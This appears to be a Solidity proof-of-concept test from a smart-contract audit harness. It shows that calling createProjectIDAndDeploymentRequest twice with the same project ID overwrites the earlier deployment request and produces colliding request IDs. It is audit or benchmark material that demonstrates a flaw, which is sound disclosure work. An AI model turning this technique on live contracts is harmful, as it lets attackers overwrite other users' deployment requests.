// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xB0B);
        _victim(user);
        _attacker(user);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));
        string memory prop = "base64Proposal";
        string memory url1 = "https://a";
        string memory url2 = "https://b";

        vm.prank(user);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid, prop, url1);

        vm.prank(user);
        (bool ok2, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                pid,
                prop,
                url2
            )
        );
        assertTrue(ok2, "second request should succeed and overwrite");

        bytes32 req2 = blueprint.getLatestDeploymentRequestID(user);
        assertEq(req1, req2, "request ids should collide");
    }
}
